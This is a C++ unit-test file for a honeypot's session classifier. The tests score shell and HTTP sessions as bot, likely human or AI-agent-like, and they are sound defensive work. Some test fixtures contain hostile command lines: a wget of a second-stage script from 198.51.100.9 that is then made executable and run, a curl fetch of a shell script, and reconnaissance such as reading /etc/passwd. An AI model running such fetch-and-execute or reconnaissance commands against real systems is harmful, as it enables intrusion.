#include <arapuca/enrich/session_classifier.hpp>

#include <gtest/gtest.h>

#include <chrono>
#include <vector>

namespace {

using arapuca::enrich::classify_session;
using arapuca::enrich::coefficient_of_variation;
using arapuca::enrich::median;
using arapuca::enrich::SessionClass;
using arapuca::enrich::SessionSignals;

TEST(Median, OddAndEvenCounts) {
    EXPECT_DOUBLE_EQ(3.0, median({1, 3, 5}));
    EXPECT_DOUBLE_EQ(4.0, median({1, 3, 5, 7}));
    EXPECT_DOUBLE_EQ(0.0, median({}));
    EXPECT_DOUBLE_EQ(5.0, median({5}));
}

TEST(Median, IgnoresInputOrder) {
    EXPECT_DOUBLE_EQ(3.0, median({5, 1, 3}));
}

TEST(CoefficientOfVariation, ConstantSeriesIsZero) {
    EXPECT_DOUBLE_EQ(0.0, coefficient_of_variation({100, 100, 100, 100}));
}

TEST(CoefficientOfVariation, SpreadSeriesIsLarge) {
    EXPECT_GT(coefficient_of_variation({10, 500, 30, 2000, 80}), 0.6);
}

TEST(CoefficientOfVariation, TooFewValuesIsZero) {
    EXPECT_DOUBLE_EQ(0.0, coefficient_of_variation({42}));
    EXPECT_DOUBLE_EQ(0.0, coefficient_of_variation({}));
}

// A session with almost nothing in it carries no evidence. Saying so is more
// useful than guessing, and most honeypot sessions are exactly this short.
TEST(Classifier, TooFewCommandsIsUnknown) {
    SessionSignals signals;
    signals.command_count = 2;
    signals.inter_command_gaps_ms = {40};

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::Unknown, result.verdict);
    EXPECT_NE(std::string::npos, result.reason.find("too few"));
}

// The gap vector used to grow with every command and stop only because the
// command cap ended the session. It now has its own cap: past it, gaps are
// dropped and the vector stops growing.
TEST(SessionSignals, GapVectorStopsGrowingAtTheCap) {
    SessionSignals signals;
    for (std::size_t i = 0; i < arapuca::limits::kMaxInterCommandGaps + 5; ++i) {
        signals.record_gap(100);
    }
    EXPECT_EQ(arapuca::limits::kMaxInterCommandGaps, signals.inter_command_gaps_ms.size());
    EXPECT_EQ(arapuca::limits::kMaxCommandsPerSession, signals.inter_command_gaps_ms.size());
}

TEST(Classifier, MiraiStyleScriptIsABot) {
    // The classic pattern: a fixed command list pasted at once.
    SessionSignals signals;
    signals.command_count = 8;
    signals.inter_command_gaps_ms = {12, 14, 11, 13, 12, 15, 12};
    signals.duration_ms = 120;

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::Bot, result.verdict);
    EXPECT_LT(result.score, 0.0);
    EXPECT_NE(std::string::npos, result.reason.find("below human typing speed"));
    EXPECT_NE(std::string::npos, result.reason.find("scripted"));
}

TEST(Classifier, PersonExploringIsLikelyHuman) {
    SessionSignals signals;
    signals.command_count = 7;
    signals.inter_command_gaps_ms = {2400, 800, 5200, 1500, 9000, 3100};
    signals.duration_ms = 22000;
    signals.used_line_editing = true;
    signals.unknown_commands = 1;

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::LikelyHuman, result.verdict);
    EXPECT_GT(result.score, 0.0);
}

// A tab is rare in a script but not impossible (a pasted string can carry
// one), so on its own it is not a verdict.
TEST(Classifier, TabCompletionAloneIsNotAVerdict) {
    SessionSignals signals;
    signals.command_count = 5;
    signals.inter_command_gaps_ms = {700, 900, 650, 800};
    signals.used_tab_completion = true;

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::Unknown, result.verdict) << result.reason;
    EXPECT_NE(std::string::npos, result.reason.find("tab completion"));
}

TEST(Classifier, TabCompletionWithPausesIsLikelyHuman) {
    SessionSignals signals;
    signals.command_count = 5;
    signals.inter_command_gaps_ms = {1700, 2900, 1650, 3800};
    signals.used_tab_completion = true;

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::LikelyHuman, result.verdict) << result.reason;
}

// A correction with the line editor is the one human signal strong enough
// alone: nothing scripted backspaces over its own input.
TEST(Classifier, LineEditingAloneIsLikelyHuman) {
    SessionSignals signals;
    signals.command_count = 3;
    signals.inter_command_gaps_ms = {700, 900};
    signals.used_line_editing = true;

    EXPECT_EQ(SessionClass::LikelyHuman, classify_session(signals).verdict);
}

// A script that waits for each prompt, run from another continent: the round
// trip puts its median between 200 and 600 ms. Before this was a verdict on
// its own, every such session stayed unknown, the likely reason the week of
// 30 November 2026 reported no verdict at all.
TEST(Classifier, PromptWaitingScriptAcrossAnOceanIsABot) {
    SessionSignals signals;
    signals.command_count = 4;
    signals.inter_command_gaps_ms = {310, 290, 450};

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::Bot, result.verdict) << result.reason;
    EXPECT_NE(std::string::npos, result.reason.find("is fast"));
}

TEST(Classifier, LongPausesAloneAreNotAVerdict) {
    SessionSignals signals;
    signals.command_count = 3;
    signals.inter_command_gaps_ms = {2500, 3000};

    EXPECT_EQ(SessionClass::Unknown, classify_session(signals).verdict);
}

// The wall clock can step backward under NTP. The gaps are taken on the
// monotonic clock and never go below zero, so a step cannot read as a
// command arriving before the one ahead of it.
TEST(GapMs, IsNeverNegative) {
    const auto now = std::chrono::steady_clock::now();
    EXPECT_EQ(0, arapuca::enrich::gap_ms(now, now - std::chrono::seconds{3}));
    EXPECT_EQ(1500, arapuca::enrich::gap_ms(now, now + std::chrono::milliseconds{1500}));
}

TEST(Classifier, MetronomeTimingIsABotEvenAtHumanSpeed) {
    // Every gap identical, at a speed a person could physically type. The
    // regularity is what gives it away: this is a script with a sleep in it.
    SessionSignals signals;
    signals.command_count = 10;
    signals.inter_command_gaps_ms = {1000, 1000, 1000, 1000, 1000, 1000, 1000, 1000, 1000};

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::Bot, result.verdict) << result.reason;
    EXPECT_LT(result.score, 0.0);
    EXPECT_NE(std::string::npos, result.reason.find("near constant"));
}

// Rhythm is only trusted with enough samples. Four nearly equal gaps are not
// evidence of scripting, and must not cancel a signal as strong as tab
// completion.
TEST(Classifier, ShortRegularSessionDoesNotCountAsScripted) {
    SessionSignals signals;
    signals.command_count = 5;
    signals.inter_command_gaps_ms = {700, 900, 650, 800};

    const auto result = classify_session(signals);
    EXPECT_EQ(std::string::npos, result.reason.find("near constant"));
}

TEST(Classifier, AmbiguousSessionStaysUnknown) {
    SessionSignals signals;
    signals.command_count = 4;
    signals.inter_command_gaps_ms = {800, 400, 900};

    const auto result = classify_session(signals);
    EXPECT_EQ(SessionClass::Unknown, result.verdict);
}

TEST(Classifier, ScoreIsClampedToTheUnitRange) {
    SessionSignals bot;
    bot.command_count = 20;
    bot.inter_command_gaps_ms = std::vector<std::int64_t>(19, 5);
    EXPECT_GE(classify_session(bot).score, -1.0);

    SessionSignals human;
    human.command_count = 20;
    human.inter_command_gaps_ms = {3000, 500, 9000, 1200, 7000, 400, 15000};
    human.used_line_editing = true;
    human.used_tab_completion = true;
    human.unknown_commands = 3;
    EXPECT_LE(classify_session(human).score, 1.0);
}

TEST(Classifier, ReasonIsNeverEmpty) {
    SessionSignals signals;
    signals.command_count = 5;
    signals.inter_command_gaps_ms = {800, 700, 900, 750};
    EXPECT_FALSE(classify_session(signals).reason.empty());
}

TEST(Classifier, VerdictNamesAreStableForTheSchema) {
    EXPECT_EQ("bot", std::string(arapuca::enrich::to_string(SessionClass::Bot)));
    EXPECT_EQ("likely_human", std::string(arapuca::enrich::to_string(SessionClass::LikelyHuman)));
    EXPECT_EQ("unknown", std::string(arapuca::enrich::to_string(SessionClass::Unknown)));
}

TEST(Classifier, MissingGapsDoesNotCrash) {
    SessionSignals signals;
    signals.command_count = 5;
    EXPECT_NO_THROW({ (void)classify_session(signals); });
}

// The agent compatible axis. The fixture is the simulated agent of
// 18 December 2026: deliberate pauses, narrating commands, a long tail of
// command lengths, no line editing. It stays unknown on the bot/human
// axis, which is the point: the two questions are separate.
TEST(AgentCompatibility, SimulatedAgentIsCompatibleAndStillUnknown) {
    SessionSignals signals;
    signals.command_count = 12;
    signals.inter_command_gaps_ms = {
        2800, 3400, 2300, 3600, 2900, 3100, 2600, 3300, 2400, 3500, 3000};
    for (const char* line : {"whoami",
                             "echo \"checking what is running here\"",
                             "ps aux",
                             "cat /etc/passwd",
                             "# now look at the home directories",
                             "ls -la /home/mdias",
                             "systemctl status nginx --no-pager",
                             "echo \"that unit looks wrong, checking the logs\"",
                             "journalctl -u nginx --since today",
                             "ss -tulpn",
                             "find /var/log -name '*.log' -mtime -2",
                             "history"}) {
        signals.note_command(line, 1);
    }

    const auto result = classify_session(signals);
    EXPECT_TRUE(result.agent_compatible) << result.agent_reason;
    EXPECT_GE(result.agent_score, arapuca::enrich::kAgentCompatibleThreshold);
    EXPECT_NE(std::string::npos, result.agent_reason.find("narrating"));
}

// A jittered script shares the deliberate pace and the clean input, and
// nothing else. Pace alone must not earn the label.
TEST(AgentCompatibility, JitteredScriptIsNotCompatible) {
    SessionSignals signals;
    signals.command_count = 8;
    signals.inter_command_gaps_ms = {1400, 3200, 2100, 3900, 1700, 2800, 2400};
    for (int i = 0; i < 8; ++i) {
        signals.note_command("id; uname -a", 2);
    }

    const auto result = classify_session(signals);
    EXPECT_FALSE(result.agent_compatible) << result.agent_reason;
    EXPECT_LT(result.agent_score, arapuca::enrich::kAgentCompatibleThreshold);
}

// A person who narrates to themselves but corrects with the editor is a
// person at a terminal; the label stays off.
TEST(AgentCompatibility, LineEditingCapsTheScore) {
    SessionSignals signals;
    signals.command_count = 6;
    signals.inter_command_gaps_ms = {2800, 3400, 2300, 3600, 2900};
    signals.used_line_editing = true;
    signals.note_command("# checking the thing I broke earlier today", 1);
    signals.note_command("echo \"still looking at the same problem\"", 1);
    signals.note_command("systemctl status nginx --no-pager", 1);
    signals.note_command("journalctl -u nginx --since today", 1);
    signals.note_command("ls -la /var/log/nginx/", 1);
    signals.note_command("tail -n 50 /var/log/nginx/error.log", 1);

    const auto result = classify_session(signals);
    EXPECT_FALSE(result.agent_compatible) << result.agent_reason;
    EXPECT_LE(result.agent_score, 0.40);
}

// Narration at machine speed is a script with comments, not a model
// reading output between commands.
TEST(AgentCompatibility, MachineSpeedCapsTheScore) {
    SessionSignals signals;
    signals.command_count = 6;
    signals.inter_command_gaps_ms = {90, 110, 80, 120, 95};
    signals.note_command("# first stage of the loader script here", 1);
    signals.note_command("echo \"downloading the second stage now\"", 1);
    signals.note_command("wget http://198.51.100.9/second-stage.sh", 1);
    signals.note_command("chmod +x /tmp/second-stage.sh", 1);
    signals.note_command("/tmp/second-stage.sh --quiet --force", 1);
    signals.note_command("echo \"second stage finished, cleaning up\"", 1);

    const auto result = classify_session(signals);
    EXPECT_FALSE(result.agent_compatible) << result.agent_reason;
    EXPECT_EQ(SessionClass::Bot, result.verdict);
}

TEST(AgentCompatibility, NoteCommandCountsShapeNotText) {
    SessionSignals signals;
    signals.note_command("id", 1);
    signals.note_command("echo marker", 1);
    signals.note_command("echo \"a phrase with spaces\"", 1);
    signals.note_command("# a comment", 1);
    signals.note_command("a; b && c", 3);
    EXPECT_EQ(2U, signals.verbose_commands);
    EXPECT_EQ(7U, signals.total_segments);
    EXPECT_EQ(0U, signals.long_commands);
    signals.note_command("find / -type f -name '*.conf' 2>/dev/null", 1);
    EXPECT_EQ(1U, signals.long_commands);
}

TEST(HttpAgentCompatibility, AdaptiveEnumerationSwitchingUserAgents) {
    arapuca::enrich::HttpSignals signals;
    signals.requests = 7;
    signals.distinct_user_agents = 3;
    signals.distinct_paths = 6;
    signals.tool_and_browser_user_agent = true;
    signals.inter_request_gaps_ms = {2400, 3100, 2800, 3500, 2600, 3000};

    const auto result = arapuca::enrich::http_agent_compatibility(signals);
    EXPECT_TRUE(result.compatible) << result.reason;
    EXPECT_NE(std::string::npos, result.reason.find("user agents"));
}

TEST(HttpAgentCompatibility, OneScannerOneUserAgentIsNotCompatible) {
    arapuca::enrich::HttpSignals signals;
    signals.requests = 40;
    signals.distinct_user_agents = 1;
    signals.distinct_paths = 38;
    signals.inter_request_gaps_ms = {120, 90, 140, 110};

    const auto result = arapuca::enrich::http_agent_compatibility(signals);
    EXPECT_FALSE(result.compatible) << result.reason;
}

TEST(HttpAgentCompatibility, TooFewRequestsIsNotALabel) {
    arapuca::enrich::HttpSignals signals;
    signals.requests = 3;
    signals.distinct_user_agents = 2;
    signals.distinct_paths = 3;
    signals.inter_request_gaps_ms = {2400, 3100};

    EXPECT_FALSE(arapuca::enrich::http_agent_compatibility(signals).compatible);
}

// Narration after the command, and markdown leaked into the shell, are the
// same tell as a leading comment: the agent is talking to its transcript.
TEST(AgentCompatibility, TrailingCommentAndMarkdownCountAsNarration) {
    SessionSignals signals;
    signals.note_command("ls -la /home  # checking who lives here", 1);
    signals.note_command("**Checking the running services next**", 1);
    signals.note_command("cat /etc/passwd # now the users", 1);
    signals.note_command("ls # short", 1);
    // A hash inside a quoted string or a URL fragment is not a comment.
    signals.note_command("curl http://198.51.100.9/a.sh#fragment", 1);
    signals.note_command("grep '#include' /usr/include/stdio.h", 1);
    EXPECT_EQ(3U, signals.verbose_commands);
}

// A short metronome is not a deliberate pace: three near-identical gaps
// used to earn the pace family because the CV gate needed five.
TEST(AgentCompatibility, ShortMetronomeIsNotDeliberatePace) {
    SessionSignals signals;
    signals.command_count = 4;
    signals.inter_command_gaps_ms = {3000, 3050, 2980};
    signals.note_command("# checking what is running here now", 1);
    signals.note_command("# and now the home directories too", 1);
    signals.note_command("ls -la /home/somebody/very/long/path", 1);
    signals.note_command("systemctl status nginx --no-pager", 1);
    const auto result = classify_session(signals);
    EXPECT_EQ(std::string::npos, result.agent_reason.find("deliberate pace"))
        << result.agent_reason;
}

// The same enumeration spread over several connections from one address
// accumulates: the signals say how many connections they span, and the
// reason names it, because a shared address can merge strangers.
TEST(HttpAgentCompatibility, EnumerationAcrossConnectionsAccumulates) {
    arapuca::enrich::HttpSignals signals;
    signals.requests = 7;
    signals.connections = 4;
    signals.distinct_user_agents = 3;
    signals.distinct_paths = 6;
    signals.tool_and_browser_user_agent = true;
    signals.inter_request_gaps_ms = {2400, 3100, 2800, 3500, 2600, 3000};

    const auto result = arapuca::enrich::http_agent_compatibility(signals);
    EXPECT_TRUE(result.compatible) << result.reason;
    EXPECT_NE(std::string::npos, result.reason.find("4 connections")) << result.reason;
}

// One request per connection, the curl/agent default: the aggregate still
// accumulates paths, user agents and gaps across the connections.
TEST(HttpAddressAggregates, AccumulatesAcrossConnections) {
    arapuca::enrich::HttpAddressAggregates aggregates;
    arapuca::enrich::HttpSignals signals;
    for (std::size_t i = 0; i < 7; ++i) {
        signals = aggregates.observe("203.0.113.9",
                                     40000 + static_cast<int>(i),
                                     i % 3,
                                     i,
                                     i == 0,
                                     i == 1,
                                     static_cast<std::int64_t>(i) * 3000);
    }
    EXPECT_EQ(7U, signals.requests);
    EXPECT_EQ(7U, signals.connections);
    EXPECT_EQ(3U, signals.distinct_user_agents);
    EXPECT_EQ(7U, signals.distinct_paths);
    EXPECT_TRUE(signals.tool_and_browser_user_agent);
    EXPECT_EQ(6U, signals.inter_request_gaps_ms.size());
}

// An address idle past the window starts again: yesterday's scanner does
// not merge with today's visitor at a reused address.
TEST(HttpAddressAggregates, IdleAddressStartsAgain) {
    arapuca::enrich::HttpAddressAggregates aggregates;
    aggregates.observe("203.0.113.9", 40000, 1, 1, false, false, 0);
    const auto signals =
        aggregates.observe("203.0.113.9", 40001, 2, 2, false, false, 11LL * 60 * 1000);
    EXPECT_EQ(1U, signals.requests);
    EXPECT_EQ(1U, signals.connections);
}

// At the cap the oldest aggregate goes, not an arbitrary one.
TEST(HttpAddressAggregates, EvictsTheOldestAtTheCap) {
    arapuca::enrich::HttpAddressAggregates aggregates(2);
    aggregates.observe("198.51.100.1", 1, 1, 1, false, false, 0);
    aggregates.observe("198.51.100.2", 1, 1, 1, false, false, 1000);
    aggregates.observe("198.51.100.2", 1, 1, 1, false, false, 2000);
    aggregates.observe("198.51.100.3", 1, 1, 1, false, false, 3000);
    EXPECT_EQ(2U, aggregates.size());
    const auto kept = aggregates.observe("198.51.100.2", 1, 1, 1, false, false, 4000);
    EXPECT_EQ(3U, kept.requests);
}

// A metronome at a deliberate-looking pace is a sleep in a script, not
// an agent reading output: the HTTP pace needs the same variation gate
// the shell axis has, or enumeration plus a fixed sleep earns the label.
TEST(HttpAgentCompatibility, MetronomePaceIsNotDeliberate) {
    arapuca::enrich::HttpSignals signals;
    signals.requests = 8;
    signals.connections = 8;
    signals.distinct_user_agents = 2;
    signals.distinct_paths = 6;
    signals.inter_request_gaps_ms = {3000, 3000, 3000, 3000, 3000, 3000, 3000};
    const auto result = arapuca::enrich::http_agent_compatibility(signals);
    EXPECT_EQ(std::string::npos, result.reason.find("deliberate pace")) << result.reason;
}

// A zero cap is a configuration mistake, not a crash: the aggregate
// keeps one address instead of dereferencing an empty map.
TEST(HttpAddressAggregates, ZeroCapDoesNotCrash) {
    arapuca::enrich::HttpAddressAggregates aggregates(0);
    const auto signals = aggregates.observe("203.0.113.9", 40000, 1, 1, false, false, 0);
    EXPECT_EQ(1U, signals.requests);
    EXPECT_EQ(1U, aggregates.size());
}

// Continuous traffic never goes idle, so without a maximum age one
// aggregate merged a reused address forever. Past the age it restarts.
TEST(HttpAddressAggregates, MaximumAgeRestartsTheAggregate) {
    arapuca::enrich::HttpAddressAggregates aggregates;
    arapuca::enrich::HttpSignals signals;
    for (std::int64_t minute = 0; minute <= 61; ++minute) {
        signals = aggregates.observe("203.0.113.9", 40000, 1, 1, false, false, minute * 60 * 1000);
    }
    EXPECT_LT(signals.requests, 62U);
}

// The gaps are a sliding window of the most recent requests, not the
// first 64: a long enumeration is judged on how it behaves now.
TEST(HttpAddressAggregates, GapsSlideWithRecentRequests) {
    arapuca::enrich::HttpAddressAggregates aggregates;
    arapuca::enrich::HttpSignals signals;
    std::int64_t now = 0;
    for (int i = 0; i < 70; ++i) {
        signals = aggregates.observe("203.0.113.9", 40000, 1, 1, false, false, now);
        now += 100;
    }
    for (int i = 0; i < 70; ++i) {
        signals = aggregates.observe("203.0.113.9", 40000, 1, 1, false, false, now);
        now += 5000;
    }
    ASSERT_EQ(64U, signals.inter_request_gaps_ms.size());
    EXPECT_EQ(5000, signals.inter_request_gaps_ms.back());
    EXPECT_EQ(5000, signals.inter_request_gaps_ms.front());
}

}  // namespace
